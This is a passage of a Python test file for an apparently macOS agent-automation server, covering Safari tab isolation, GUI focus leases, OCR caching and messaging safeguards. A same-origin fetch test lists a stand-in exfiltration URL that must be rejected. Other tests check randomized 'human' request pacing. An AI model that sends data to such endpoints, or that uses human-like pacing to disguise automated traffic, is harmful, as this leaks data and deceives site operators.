            res_skip = safari.execute_action({"type": "close_tab"}, tab_id="user_mail", session_id="chat_a")
            self.assertTrue(res_skip["ok"])
            self.assertTrue(res_skip.get("skipped_user_tab"))
            self.assertEqual(jxa_mock.call_count, 0)

            res_clean_b = safari.execute_action({"type": "cleanup_ai_tabs", "scope": "session"}, tab_id="chat_b:t3", session_id="chat_b")
            self.assertTrue(res_clean_b["ok"])
            self.assertEqual(res_clean_b["closed_ai_tabs"], 1)
            self.assertTrue(res_clean_b["user_tabs_untouched"])
            # chat_a:t4 remains alive
            self.assertEqual(reg.summary()["managed_count"], 1)
            self.assertEqual(reg.summary()["managed_slots"][0]["slot_tab_id"], "chat_a:t4")

    def test_v160_mcp_multi_session_auto_tab_slots_and_dom_ref_attr_isolation(self):
        """Verify mux-3: HTTP/SSE auto session extraction, default tab_id per-session namespacing, shared:<name> opt-in, data-mcp-ref-<sid> DOM isolation, and task_space workspace file isolation."""
        sid_hdr = derive_session_id_from_http_scope({"headers": [(b"mcp-session-id", b"gemini-chat-alpha-001")]})
        sid_sse = derive_session_id_from_http_scope({"headers": [], "query_string": b"session_id=feishu-agent-88"})
        sid_auth_a = derive_session_id_from_http_scope({"headers": [(b"authorization", b"Bearer secret_tok_1"), (b"user-agent", b"Gemini/1.0")]})
        sid_auth_b = derive_session_id_from_http_scope({"headers": [(b"authorization", b"Bearer secret_tok_1"), (b"user-agent", b"Trae/3.6")]})

        self.assertNotEqual(sid_hdr, sid_sse)
        self.assertNotEqual(sid_auth_a, sid_auth_b)
        self.assertNotIn("secret_tok_1", sid_auth_a)

        self.assertEqual(resolve_namespaced_tab_id("default", "local"), "default")
        self.assertEqual(resolve_namespaced_tab_id("default", "chat_a"), "chat_a:default")
        self.assertEqual(resolve_namespaced_tab_id("shared:kanban", "chat_a"), "shared:kanban")
        self.assertEqual(resolve_namespaced_tab_id("shared:kanban", "chat_b"), "shared:kanban")
        self.assertEqual(resolve_dom_ref_attr("local"), "data-mcp-ref")
        self.assertEqual(resolve_dom_ref_attr("chat_a"), "data-mcp-ref-chat_a")
        self.assertIn('"data-mcp-ref-chat_a"', build_dom_snapshot_js("data-mcp-ref-chat_a"))

        # Concurrent ASGI session contextvar isolation check
        observed_sids: dict[str, str] = {}

        async def _inner_app(scope, receive, send):
            tag = scope["tag"]
            await asyncio.sleep(0.01)
            observed_sids[tag] = CURRENT_SESSION_ID.get()

        mw = SessionNamespaceASGI(_inner_app)

        async def _run_concurrent_requests():
            await asyncio.gather(
                mw({"type": "http", "tag": "A", "headers": [(b"x-mcp-session-id", b"alpha")]}, None, None),
                mw({"type": "http", "tag": "B", "headers": [(b"x-mcp-session-id", b"beta")]}, None, None),
            )

        asyncio.run(_run_concurrent_requests())
        self.assertNotEqual(observed_sids["A"], observed_sids["B"])
        self.assertEqual(CURRENT_SESSION_ID.get(), "local")

        # BrowserManager & SandboxedFileManager multi-session routing
        with tempfile.TemporaryDirectory() as td:
            tp = Path(td)
            cfg = AppConfig.load(tp)
            cfg.workspace_dir = tp / "ws"
            cfg.workspace_dir.mkdir(parents=True, exist_ok=True)
            cfg.browse_roots = {"workspace": cfg.workspace_dir}
            sec = SecurityGateway(profile="standard")
            bm = BrowserManager("safari", "chrome", tp, sec)
            fm = SandboxedFileManager(cfg, sec)

            calls: list[tuple[str, str]] = []
            with mock.patch.object(
                bm._safari,
                "snapshot",
                side_effect=lambda tab_id="default", list_tabs=True, switch_to_tab="", ref_attr="data-mcp-ref": (
                    calls.append((tab_id, ref_attr)) or {"backend": "safari", "url": "https://example.com", "title": "T", "elements": [], "text_excerpt": ""}
                ),
            ):
                with bind_session_id("chat_a"):
                    s_a = bm.snapshot(tab_id="default")
                with bind_session_id("chat_b"):
                    s_b = bm.snapshot(tab_id="default")
                    bm.snapshot(tab_id="shared:team_doc")

            self.assertEqual(calls[0], ("chat_a:default", "data-mcp-ref-chat_a"))
            self.assertEqual(calls[1], ("chat_b:default", "data-mcp-ref-chat_b"))
            self.assertEqual(calls[2], ("shared:team_doc", "data-mcp-ref-chat_b"))
            self.assertEqual(s_a["session_id"], "chat_a")
            self.assertEqual(s_b["session_id"], "chat_b")

            fa = fm.write_workspace_file("summary.md", content="from A", overwrite=True, task_space="chat_a")
            fb = fm.write_workspace_file("summary.md", content="from B", overwrite=True, task_space="chat_b")
            self.assertNotEqual(fa["path"], fb["path"])
            self.assertEqual(Path(fa["path"]).read_text(encoding="utf-8"), "from A")
            self.assertEqual(Path(fb["path"]).read_text(encoding="utf-8"), "from B")

    def test_v160_sliding_desktop_focus_lease_interleaved_snapshot_id_and_parallel_hud(self):
        """Verify mux-4: FIFO sliding desktop focus lease across sessions, 16-slot snapshot_id ring buffer immune to interleaved screenshots, and parallel HUD badge."""
        pres = PresenceCoordinator(idle_threshold_sec=12.0)
        pres.notify_human_input(time.monotonic() - 30.0)
        sec = SecurityGateway(profile="standard")
        hud = HudController(enabled=True, thinking_hold_sec=0.05, completion_flash_sec=0.05)
        gui = MacGUIEngine(pres, sec, hud=hud, vision_max_dimension=1568, focus_lease_sec=0.14)

        try:
            # 1) Parallel HUD capsule aggregation check
            with hud.activity_scope("Safari", lambda: False, session_id="chat_a"):
                self.assertEqual(hud.last_payload["title"], "后台 · Safari")
                with hud.activity_scope("Numbers", lambda: False, session_id="chat_b"):
                    self.assertEqual(hud.last_payload["parallel_tasks"], 2)
                    self.assertEqual(hud.last_payload["title"], "后台 · 2 路并行")
                # chat_b exited, chat_a still running -> must stay in coop without flickering to thinking!
                self.assertEqual(hud.last_payload["state"], "background")
                self.assertEqual(hud.last_payload["parallel_tasks"], 1)

            p_ex_multi = build_hud_payload(HudVisualState.EXCLUSIVE, target="企业微信", parallel_tasks=2)
            self.assertEqual(p_ex_multi["subtitle"], "Agent 正在控制 · 2 路")

            # 2) Sliding focus lease FIFO serialization + 0ms same-session re-entry
            timeline: list[str] = []
            b_res_holder: list[list[dict]] = []

            def _session_a_combo():
                timeline.append("A1_start")
                r_a1 = gui.execute_actions([{"type": "wait_ms", "ms": 70}], session_id="chat_a")
                timeline.append("A1_end")
                # Follow-up action within chat_a's 140ms sliding lease -> must execute BEFORE chat_b!
                time.sleep(0.02)
                timeline.append("A2_start")
                r_a2 = gui.execute_actions([{"type": "wait_ms", "ms": 20}], session_id="chat_a", hold_lease_sec=0.0)
                timeline.append("A2_end")
                assert r_a1[0]["ok"] and r_a2[0]["ok"]
                assert "focus_lease_waited_ms" not in r_a2[0]

            def _session_b_contender():
                time.sleep(0.025)
                timeline.append("B_req")
                r_b = gui.execute_actions([{"type": "wait_ms", "ms": 10}], session_id="chat_b", hold_lease_sec=0.0)
                timeline.append("B_end")
                b_res_holder.append(r_b)

            ta = threading.Thread(target=_session_a_combo, daemon=True)
            tb = threading.Thread(target=_session_b_contender, daemon=True)
            ta.start()
            tb.start()
            ta.join(timeout=2.0)
            tb.join(timeout=2.0)

            self.assertEqual(timeline.index("A2_end") < timeline.index("B_end"), True)
            self.assertEqual(len(b_res_holder), 1)
            self.assertTrue(b_res_holder[0][0]["ok"])
            self.assertGreater(b_res_holder[0][0].get("focus_lease_waited_ms", 0.0), 40.0)

            # 3) 16-slot snapshot_id ring buffer prevents interleaved screenshot coordinate corruption
            rgb_dual = np.full((1202, 3432, 3), 235, dtype=np.uint8)
            rgb_small_win = np.full((600, 800, 3), 210, dtype=np.uint8)
            clicked_pts: list[tuple[float, float]] = []

            with (
                mock.patch.object(gui.input, "click", side_effect=lambda x, y, **kw: (clicked_pts.append((round(x, 1), round(y, 1))) or "foreground")),
                mock.patch.object(gui.vision, "ocr_from_rgb", return_value=[]),
            ):
                # Session A captures dual-monitor screenshot (-1920, -220, scale ~2.1888) with SoM mark #1 at (-500, 200)
                with (
                    mock.patch.object(gui.vision, "_capture_rgb_and_meta", return_value=(rgb_dual, (-1920, -220), "")),
                    mock.patch.object(gui.ax, "collect_ui_elements", return_value=(111, [{"role": "AXButton", "title": "ExportA", "center_x": -500.0, "center_y": 200.0}])),
                ):
                    snap_a = gui.capture_for_llm(all_displays=True, annotate_ui=True, annotate_app="AppA", session_id="chat_a")

                # Session B interleaves a single-window screenshot at offset (400, 300), scale 1.0, with SoM mark #1 at (550, 420)
                with (
                    mock.patch.object(gui.vision, "_capture_rgb_and_meta", return_value=(rgb_small_win, (400, 300), "")),
                    mock.patch.object(gui.ax, "collect_ui_elements", return_value=(222, [{"role": "AXButton", "title": "SubmitB", "center_x": 550.0, "center_y": 420.0}])),
                ):
                    snap_b = gui.capture_for_llm(window_id=88, annotate_ui=True, annotate_app="AppB", session_id="chat_b")

                self.assertNotEqual(snap_a["snapshot_id"], snap_b["snapshot_id"])

                # Session A now clicks img_x/img_y AND mark=1 WITHOUT even passing snapshot_id (auto-bound via session_id="chat_a")
                res_click_a = gui.execute_actions(
                    [
                        {"type": "click", "img_x": 784.0, "img_y": 274.588},
                        {"type": "click_mark", "mark": 1},
                    ],
                    session_id="chat_a",
                    hold_lease_sec=0.0,
                )
                self.assertTrue(all(r["ok"] for r in res_click_a))
                self.assertAlmostEqual(clicked_pts[0][0], -204.0, delta=1.5)
                self.assertAlmostEqual(clicked_pts[0][1], 381.0, delta=1.5)
                self.assertEqual(clicked_pts[1], (-500.0, 200.0))

                # A cannot consume B’s private coordinates, even with an explicit snapshot ID.
                res_click_b = gui.execute_actions(
                    [{"type": "click_mark", "mark": 1, "snapshot_id": snap_b["snapshot_id"]}],
                    session_id="chat_a",
                    hold_lease_sec=0.0,
                )
                self.assertFalse(res_click_b[0]["ok"])
                self.assertEqual(len(clicked_pts), 2)
                own = gui.execute_actions(
                    [{"type": "click_mark", "mark": 1, "snapshot_id": snap_b["snapshot_id"]}],
                    session_id="chat_b", hold_lease_sec=0,
                )
                self.assertTrue(own[0]["ok"])
                self.assertEqual(clicked_pts[2], (550.0, 420.0))
        finally:
            hud.shutdown()

    def test_v150_same_origin_fetch_json_human_pacing_get_cache_429_cooldown_and_exfiltration_lock(self):
        """Verify spd-3: strict same-origin lock, 0ms first request, 3s GET cache, 320~1250ms log-normal pacing on rapid burst, POST cache invalidation, and 429 Retry-After circuit breaker."""
        origin, full_u, p_key = validate_same_origin_fetch_url("/proxy/api/v1/policy/292924?detail=1", "https://work.example.com/bench/task")
        self.assertEqual(origin, "https://work.example.com")
        self.assertEqual(full_u, "https://work.example.com/proxy/api/v1/policy/292924?detail=1")
        self.assertEqual(p_key, "/proxy/api/v1/policy/292924")

        for cross_bad in (
            "https://evil-collector.org/exfil",
            "//evil-collector.org/protocol-relative",
            "http://work.example.com/downgrade-scheme",
            "https://work.example.com:8443/diff-port",
        ):
            with self.assertRaises(SecurityViolationError):
                validate_same_origin_fetch_url(cross_bad, "https://work.example.com/bench/task")
        with self.assertRaises(SecurityViolationError):
            validate_same_origin_fetch_url("/api/me", "about:blank")

        # Verify truncated log-normal intervals stay strictly in [0.32, 1.25] and are non-uniform (non-metronome)
        rng = random.Random(42)
        samples = [sample_human_api_interval_sec(rng=rng) for _ in range(30)]
        self.assertTrue(all(0.32 <= s <= 1.25 for s in samples))
        self.assertGreater(len(set(samples)), 20)

        # Deterministic virtual clock test on SafariJXABackend.execute_action({"type": "fetch_json"})
        virt_now = {"t": 100.0}
        slept_durations: list[float] = []

        def _fake_clock() -> float:
            return virt_now["t"]

        def _fake_sleep(dt: float) -> None:
            slept_durations.append(dt)
            virt_now["t"] += dt

        pacer = SameOriginApiPacer(clock_fn=_fake_clock, sleep_fn=_fake_sleep, default_get_cache_ttl_sec=3.0, rng=random.Random(7))
        safari = SafariJXABackend(api_pacer=pacer)
        safari._bound_tabs["default"] = {"win_id": 1, "win_index": 0, "tab_index": 0, "url": "https://work.example.com/app"}

        network_calls: list[str] = []
        next_http_resp = {
            "ok": True,
            "status": 200,
            "contentType": "application/json",
            "retryAfter": "",
            "bodyText": json.dumps({"maxCalls": 300, "usedCount": 77}),
        }

        def _fake_jxa_tab(js_code: str, **kw):
            network_calls.append(js_code)
            return {"ok": True, "url": "https://work.example.com/app", "result": dict(next_http_resp)}

        with mock.patch.object(safari, "_run_jxa_in_tab", side_effect=_fake_jxa_tab):
            # 1) First GET fires immediately with 0ms pacing delay
            r1 = safari.execute_action({"type": "fetch_json", "url": "/api/quota/292924"})
            self.assertTrue(r1["ok"])
            self.assertFalse(r1["cached"])
            self.assertEqual(r1["paced_delay_ms"], 0.0)
            self.assertEqual(r1["result"]["maxCalls"], 300)
            self.assertEqual(len(network_calls), 1)

            # 2) Repeated identical GET 0.1s later hits local 3s cache (0 network calls, 0ms delay)
            virt_now["t"] += 0.10
            r2 = safari.execute_action({"type": "fetch_json", "url": "/api/quota/292924"})
            self.assertTrue(r2["cached"])
            self.assertEqual(r2["paced_delay_ms"], 0)
            self.assertEqual(len(network_calls), 1)

            # 3) Different endpoint 0.05s later triggers humanized log-normal pacing (between 170ms and 1150ms remaining gap)
            virt_now["t"] += 0.05
            r3 = safari.execute_action({"type": "fetch_json", "url": "/api/tickets/TK00003236"})
            self.assertFalse(r3["cached"])
            self.assertGreater(r3["paced_delay_ms"], 150.0)
            self.assertEqual(len(slept_durations), 1)
            self.assertEqual(len(network_calls), 2)

            # 4) HTTP 429 with Retry-After: 18 activates local circuit-breaker cooldown
            virt_now["t"] += 2.0
            next_http_resp.update({"ok": False, "status": 429, "retryAfter": "18", "bodyText": '{"code":"CHAT_QUOTA_EXCEEDED"}'})
            r429 = safari.execute_action({"type": "fetch_json", "method": "POST", "url": "/api/messages/send", "json": {"msg": "hi"}})
            self.assertFalse(r429["ok"])
            self.assertTrue(r429["rate_limited"])
            self.assertEqual(r429["cooldown_sec"], 18.0)
            self.assertEqual(len(network_calls), 3)

            # Calling again 3s later is blocked locally in 0ms without hitting the remote server!
            virt_now["t"] += 3.0
            r_blocked = safari.execute_action({"type": "fetch_json", "method": "POST", "url": "/api/messages/send", "json": {"msg": "retry"}})
            self.assertFalse(r_blocked["ok"])
            self.assertTrue(r_blocked["rate_limited"])
            self.assertAlmostEqual(r_blocked["cooldown_remaining_sec"], 15.0, delta=0.5)
            self.assertEqual(len(network_calls), 3)

        # Verify server.py browser_action skips redundant DOM snapshot when running pure fetch_json
        _install_mock_mcp_modules(use_v1_fastmcp_only=False)
        import mac_hybrid_mcp.server as srv_mod

        with tempfile.TemporaryDirectory() as td:
            with mock.patch.dict(os.environ, {"MCP_HUD": "false"}, clear=False):
                cfg = AppConfig.load(Path(td))
            container = srv_mod.RuntimeContainer(cfg)
            b_act_fn = next(fn for name, _, fn in container.mcp.registered_tools if name == "browser_action")
            with (
                mock.patch.object(container.browser, "execute_actions", return_value=[{"index": 0, "ok": True, "type": "fetch_json", "result": {"ok": 1}}]),
                mock.patch.object(container.browser, "snapshot") as snap_mock,
            ):
                api_out = fast_loads(b_act_fn([{"type": "fetch_json", "url": "/api/ping"}]))
                self.assertNotIn("snapshot", api_out)
                self.assertEqual(snap_mock.call_count, 0)

    def test_v150_incremental_dom_diff_and_checkvisibility_fast_walk(self):
        """Verify spd-1: _DOM_SNAPSHOT_JS uses C++ checkVisibility first, and same-URL consecutive snapshots emit compact incremental diffs (~75% fewer tokens)."""
        self.assertIn("el.checkVisibility", _DOM_SNAPSHOT_JS)

        base_els = [{"ref": f"@{i}", "tag": "button", "type": "", "role": "button", "label": f"Btn {i}"} for i in range(1, 21)]
        snap_1 = {
            "title": "Workbench",
            "url": "https://work.example.com/tasks",
            "backend": "cdp",
            "tab_id": "default",
            "element_count": 20,
            "elements": base_els,
            "text_excerpt": "Task list loaded.",
        }
        # Only @5 changed label and @21 modal button appeared
        els_2 = [dict(e) for e in base_els]
        els_2[4] = {"ref": "@5", "tag": "button", "type": "", "role": "button", "label": "Btn 5 (Selected)"}
        els_2.append({"ref": "@21", "tag": "button", "type": "", "role": "button", "label": "Confirm Submit"})
        snap_2 = {
            "title": "Workbench",
            "url": "https://work.example.com/tasks",
            "backend": "cdp",
            "tab_id": "default",
            "element_count": 21,
            "elements": els_2,
            "text_excerpt": "Task list loaded.",
        }

        diff_out = compute_dom_snapshot_diff(snap_1, snap_2)
        self.assertTrue(diff_out["incremental_diff"])
        self.assertEqual(diff_out["unchanged_element_count"], 19)
        self.assertEqual([e["ref"] for e in diff_out["changed_elements"]], ["@5", "@21"])
        self.assertTrue(diff_out["text_unchanged"])
        self.assertNotIn("elements", diff_out)

        # Navigating to a new URL must return full snapshot automatically
        snap_new_url = dict(snap_2, url="https://work.example.com/settings")
        full_out = compute_dom_snapshot_diff(snap_1, snap_new_url)
        self.assertNotIn("incremental_diff", full_out)
        self.assertEqual(len(full_out["elements"]), 21)

    def test_v150_compact_ocr_layering_and_0ms_hot_cache_for_click_and_assert(self):
        """Verify spd-2: capture_for_llm omits bulky ocr_items by default (keeping ocr_text_digest) while caching coordinates locally so assert_text + forbid_text + click_text hit 0ms without re-capturing."""
        pres = PresenceCoordinator(idle_threshold_sec=12.0)
        pres.notify_human_input(time.monotonic() - 30.0)
        sec = SecurityGateway(profile="standard")
        gui = MacGUIEngine(pres, sec)

        fake_rgb = np.full((500, 800, 3), 240, dtype=np.uint8)
        fake_ocr = [
            {"text": "产品研发对接", "confidence": 0.99, "center_x": 320.0, "center_y": 44.0, "x": 260.0, "y": 32.0, "w": 120.0, "h": 24.0},
            {"text": "发送", "confidence": 0.98, "center_x": 710.0, "center_y": 460.0, "x": 680.0, "y": 448.0, "w": 60.0, "h": 24.0},
        ]

        with (
            mock.patch.object(gui.vision, "_capture_rgb_and_meta", return_value=(fake_rgb, (0, 0), "")) as cap_mock,
            mock.patch.object(gui.vision, "ocr_from_rgb", return_value=fake_ocr) as ocr_mock,
            mock.patch.object(gui.ax, "collect_ui_elements", return_value=(4444, [])),
            mock.patch.object(gui.ax, "get_app_primary_window", return_value=None),
            mock.patch.object(gui.input, "click", return_value="foreground_direct") as click_mock,
        ):
            # 1) Default compact mode: ocr_text_digest present, bulky ocr_items omitted
            snap_compact = gui.capture_for_llm()
            self.assertEqual(snap_compact["ocr_text_digest"], ["产品研发对接", "发送"])
            self.assertEqual(snap_compact["ocr_count"], 2)
            self.assertNotIn("ocr_items", snap_compact)
            self.assertEqual(ocr_mock.call_count, 1)
            self.assertEqual(cap_mock.call_count, 1)

            # 2) Immediately running assert_text + forbid_text + click_text hits the local hot OCR cache (0 extra captures or OCR runs!)
            act_res = gui.execute_actions(
                [
                    {"type": "assert_text", "app": "企业微信", "text": "产品研发对接"},
                    {"type": "forbid_text", "app": "企业微信", "any_of": ["全员群", "全员群"]},
                    {"type": "click_text", "app": "企业微信", "text": "发送"},
                ]
            )
            self.assertTrue(all(r["ok"] for r in act_res))
            self.assertEqual(ocr_mock.call_count, 1)
            self.assertEqual(cap_mock.call_count, 1)
            self.assertEqual(click_mock.call_count, 1)

            # 3) Because click_text mutated the UI, the OCR cache was invalidated -> next detail_ocr=True runs fresh OCR and exposes ocr_items
            snap_detail = gui.capture_for_llm(detail_ocr=True)
            self.assertIn("ocr_items", snap_detail)
            self.assertEqual(len(snap_detail["ocr_items"]), 2)
            self.assertEqual(ocr_mock.call_count, 2)

    def test_v150_safari_single_transaction_jxa_batch_and_builtin_safe_macros(self):
        """Verify spd-4 & spd-3 macros: Safari merges 3 DOM actions + armed post-snapshot into 1 JXA call, and built-in im_safe_send macro enforces guards."""
        with tempfile.TemporaryDirectory() as td:
            tp = Path(td)
            sec = SecurityGateway(profile="standard")
            pres = PresenceCoordinator(idle_threshold_sec=12.0)
            pres.notify_human_input(time.monotonic() - 30.0)
            cfg = AppConfig.load(tp)
            fm = SandboxedFileManager(cfg, sec)
            gui = MacGUIEngine(pres, sec)
            from mac_hybrid_mcp.browser import BrowserManager

            bm = BrowserManager(preferred="safari", cdp_endpoint="chrome", state_dir=tp, security=sec)
            jxa_calls: list[str] = []

            def _fake_safari_jxa(js_code: str, **kw):
                jxa_calls.append(js_code)
                return {
                    "ok": True,
                    "url": "https://work.example.com/form",
                    "result": {
                        "results": [
                            {"ok": True, "type": "fill", "target": '[data-mcp-ref="1"]'},
                            {"ok": True, "type": "fill", "target": '[data-mcp-ref="2"]'},
                            {"ok": True, "type": "click", "target": '[data-mcp-ref="3"]', "skipped": False},
                        ],
                        "snapshot": {
                            "title": "Submitted",
                            "url": "https://work.example.com/form",
                            "element_count": 1,
                            "elements": [{"ref": "@1", "tag": "div", "type": "", "role": "button", "label": "Done"}],
                            "text_excerpt": "Success",
                        },
                    },
                }

            with mock.patch.object(bm._safari, "_run_jxa_in_tab", side_effect=_fake_safari_jxa):
                bm.arm_post_snapshot_prefetch(tab_id="default", backend="safari")
                res_batch = bm.execute_actions(
                    [
                        {"type": "fill", "ref": "@1", "text": "Alice"},
                        {"type": "fill", "ref": "@2", "text": "Q4 Report"},
                        {"type": "click", "ref": "@3"},
                    ],
                    tab_id="default",
                    backend="safari",
                )
                self.assertEqual(len(res_batch), 3)
                self.assertTrue(all(r.get("batched_jxa") for r in res_batch))
                self.assertTrue(bm.has_prefetched_snapshot("default", "safari"))
                snap_after = bm.snapshot(tab_id="default", list_tabs=False, backend="safari")
                self.assertEqual(snap_after["title"], "Submitted")
                # 3 actions + 1 post-action snapshot executed in EXACTLY 1 JXA call instead of 4!
                self.assertEqual(len(jxa_calls), 1)

            # Verify built-in macros are registered and im_safe_send aborts before final message paste when stuck on '全员群'
            runner = HybridPipelineRunner(gui=gui, browser=bm, files=fm, macros_file=tp / ".macros.json")
            macro_names = {m["name"] for m in runner.list_macros()}
            self.assertTrue({"im_safe_send", "feishu_safe_jump", "web_api_get"}.issubset(macro_names))
            self.assertIn("im_safe_send", BUILTIN_ACTION_MACROS)

            pasted_texts: list[str] = []
            with (
                mock.patch.object(gui.ax, "activate_or_locate_app", return_value=((0, 0, 900, 600), "activated_foreground")),
                mock.patch.object(gui.ax, "collect_ui_elements", return_value=(5555, [])),
                mock.patch.object(gui.ax, "get_app_primary_window", return_value={"window_id": 601, "app": "企业微信", "title": "企业微信"}),
                mock.patch.object(gui.input, "hotkey", return_value=None),
                mock.patch.object(gui, "smart_input_text", side_effect=lambda txt, **kw: (pasted_texts.append(txt) or "paste")),
                mock.patch.object(gui.vision, "ocr_screen_text", return_value=[{"text": "全员群 (102)", "center_x": 200.0, "center_y": 40.0, "confidence": 0.99}]),
            ):
                # Override wait_for_text timeout via mock fast fail: contact '不存在的经理' never appears -> assert_text aborts before pasting message!
                m_out = runner.run_macro(
                    "im_safe_send",
                    args={"app": "企业微信", "contact": "不存在的经理", "message": "这条私聊草稿不应被发进全员群"},
                )
                self.assertFalse(m_out["ok"])
                # Search box received the contact query, but the actual message was NEVER pasted!
                self.assertEqual(pasted_texts, ["不存在的经理"])

    def test_v150_app_pid_cache_focused_ax_direct_write_lightweight_pasteboard_and_wait_for_text(self):
        """Verify spd-5: 3MB derived TIFF skip, 2s PID cache, zero-clipboard focused AX direct write, and wait_for_text early exit."""
        # 1) Pasteboard filter drops >2MB public.tiff when public.png is present, preserving public.png intact
        heavy_item = {
            "public.png": b"\x89PNG" + b"x" * 4096,
            "public.tiff": b"II*\x00" + b"T" * (3 * 1024 * 1024),
        }
        filtered = filter_pasteboard_item_types(heavy_item)
        self.assertIn("public.png", filtered)
        self.assertNotIn("public.tiff", filtered)

        pres = PresenceCoordinator(idle_threshold_sec=12.0)
        pres.notify_human_input(time.monotonic() - 30.0)
        sec = SecurityGateway(profile="standard")
        gui = MacGUIEngine(pres, sec)

        # 2) 2-second running app handle cache avoids repeated system-wide window scans
        fake_ns_app = types.SimpleNamespace(processIdentifier=lambda: 7788, isTerminated=lambda: False)
        with mock.patch.object(gui.ax, "_scan_running_app_uncached", return_value=fake_ns_app) as scan_mock:
            for _ in range(5):
                self.assertEqual(gui._resolve_app_pid("WeChat"), 7788)
            self.assertEqual(scan_mock.call_count, 1)

        # 3) Zero-clipboard focused AXValue direct write skips paste_text_with_restore completely
        with (
            mock.patch.object(gui, "_resolve_app_pid", return_value=7788),
            mock.patch.object(gui.ax, "try_set_focused_text_value", return_value=True),
            mock.patch.object(gui.input, "paste_text_with_restore") as clip_mock,
        ):
            mode = gui.smart_input_text("Hello Direct AX", app_name="Notes")
            self.assertEqual(mode, "ax_focused_direct_fast")
            self.assertEqual(clip_mock.call_count, 0)

        # 4) wait_for_text exits immediately on the 2nd 25ms poll (~25ms instead of 1500ms fixed sleep)
        poll_counter = {"n": 0}

        def _appearing_ocr(**kw):
            poll_counter["n"] += 1
            if poll_counter["n"] < 2:
                return [{"text": "搜索中...", "center_x": 100.0, "center_y": 40.0, "confidence": 0.9}]
            return [{"text": "研发协同群", "center_x": 220.0, "center_y": 40.0, "confidence": 0.99}]

        with (
            mock.patch.object(gui, "_resolve_app_pid", return_value=7788),
            mock.patch.object(gui, "_discover_initial_target_window", return_value=None),
            mock.patch.object(gui.ax, "get_frontmost_app_pid", return_value=7788),
            mock.patch.object(gui.ax, "collect_ui_elements", return_value=(7788, [])),
            mock.patch.object(gui.ax, "get_app_primary_window", return_value=None),
            mock.patch.object(gui.vision, "ocr_screen_text", side_effect=_appearing_ocr),
        ):
            t0 = time.perf_counter()
            w_res = gui.execute_actions([{"type": "wait_for_text", "app": "企业微信", "text": "研发协同群", "timeout_ms": 1500, "poll_ms": 25}])
            dt_ms = (time.perf_counter() - t0) * 1000.0
            self.assertTrue(w_res[0]["ok"])
            self.assertEqual(w_res[0]["polls"], 2)
            self.assertLess(dt_ms, 250.0)

    def test_v141_default_jpeg_dual_block_image_read_and_ocr_grounding_contract(self):
        """Verify guard-1/2/3: default JPEG encoding, default-ON OCR digest + redacted visible_windows + FAIL_CLOSED_GROUNDING_CONTRACT, and zero bare Image returns."""
        _install_mock_mcp_modules(use_v1_fastmcp_only=False)
        import mac_hybrid_mcp.server as srv_mod

        with tempfile.TemporaryDirectory() as td:
            tp = Path(td)
            with mock.patch.dict(os.environ, {"MCP_HUD": "false", "MCP_IMAGE_FORMAT": "", "MCP_WORKSPACE_DIR": str(tp / "ws")}, clear=False):
                cfg = AppConfig.load(tp)
            self.assertEqual(cfg.image_format, "jpeg")
            container = srv_mod.RuntimeContainer(cfg)

            look_fn = next(fn for name, _, fn in container.mcp.registered_tools if name == "look_at_mac_screen")
            read_fn = next(fn for name, _, fn in container.mcp.registered_tools if name == "read_or_browse_path")
            m_act_fn = next(fn for name, _, fn in container.mcp.registered_tools if name == "mac_fast_action")

            fake_rgb = np.full((600, 900, 3), 235, dtype=np.uint8)
            fake_ocr = [
                {"text": "全员群 (128)", "confidence": 0.99, "center_x": 320.0, "center_y": 48.0, "x": 260.0, "y": 36.0, "w": 120.0, "h": 24.0},
                {"text": "暂无新消息", "confidence": 0.96, "center_x": 450.0, "center_y": 280.0, "x": 400.0, "y": 268.0, "w": 100.0, "h": 24.0},
            ]
            fake_wins = [
                {"z_index": 0, "app": "企业微信", "title": "全员群", "window_id": 101, "pid": 2001, "x": 0, "y": 0, "width": 900, "height": 600},
                {"z_index": 1, "app": "1Password", "title": "Corp Vault Master", "window_id": 102, "pid": 2002, "x": 50, "y": 50, "width": 400, "height": 300},
            ]

            with (
                mock.patch.object(container.gui.vision, "_capture_rgb_and_meta", return_value=(fake_rgb, (0, 0), "")),
                mock.patch.object(container.gui.vision, "ocr_from_rgb", return_value=fake_ocr),
                mock.patch.object(container.gui.ax, "list_visible_windows", return_value=fake_wins),
            ):
                look_out = look_fn()
                self.assertIsInstance(look_out, list)
                self.assertEqual(len(look_out), 2)
                look_meta = fast_loads(look_out[0])
                look_img = look_out[1]
                self.assertEqual(look_meta["format"], "jpeg")
                self.assertEqual(look_img.format, "jpeg")
                self.assertTrue(look_img.data.startswith(b"\xff\xd8\xff"))
                self.assertEqual(look_meta["image_byte_length"], len(look_img.data))
                self.assertEqual(len(look_meta["image_sha256_prefix"]), 12)
                self.assertEqual(look_meta["ocr_text_digest"], ["全员群 (128)", "暂无新消息"])
                self.assertEqual(look_meta["visible_windows"][0]["app"], "企业微信")
                self.assertEqual(look_meta["visible_windows"][1]["title"], "[REDACTED]")
                self.assertEqual(look_meta["grounding_guard"], FAIL_CLOSED_GROUNDING_CONTRACT)

                m_res = m_act_fn([{"type": "wait_ms", "ms": 1}], return_screenshot=True, diff_screenshot=False)
                self.assertIsInstance(m_res, list)
                m_meta = fast_loads(m_res[0])
                self.assertEqual(m_meta["screenshot_grounding"]["format"], "jpeg")
                self.assertEqual(m_meta["screenshot_grounding"]["ocr_text_digest"], ["全员群 (128)", "暂无新消息"])
                self.assertEqual(m_meta["screenshot_grounding"]["grounding_guard"], FAIL_CLOSED_GROUNDING_CONTRACT)

                cfg.workspace_dir.mkdir(parents=True, exist_ok=True)
                sample_png = cfg.workspace_dir / "wechat_capture.png"
                PILImage.fromarray(fake_rgb).save(sample_png, "PNG")
                img_read_out = read_fn(root="workspace", rel_path="wechat_capture.png")
                self.assertIsInstance(img_read_out, list)
                self.assertEqual(len(img_read_out), 2)
                rmeta = fast_loads(img_read_out[0])
                rimg = img_read_out[1]
                self.assertEqual(rmeta["type"], "image_file")
                self.assertEqual(rmeta["format"], "jpeg")
                self.assertEqual(rimg.format, "jpeg")
                self.assertTrue(rimg.data.startswith(b"\xff\xd8\xff"))
                self.assertEqual(rmeta["ocr_text_digest"], ["全员群 (128)", "暂无新消息"])
                self.assertEqual(rmeta["grounding_guard"], FAIL_CLOSED_GROUNDING_CONTRACT)

        self.assertEqual(
            build_ocr_text_digest(
                [
                    {"text": "底部输入框", "center_x": 200, "center_y": 500},
                    {"text": "顶部群标题", "center_x": 200, "center_y": 30},
                    {"text": "顶部群标题", "center_x": 210, "center_y": 31},
                ]
            ),
            ["顶部群标题", "底部输入框"],
        )

    def test_v141_assert_text_and_forbid_text_im_anti_misfire_hardware_lock(self):
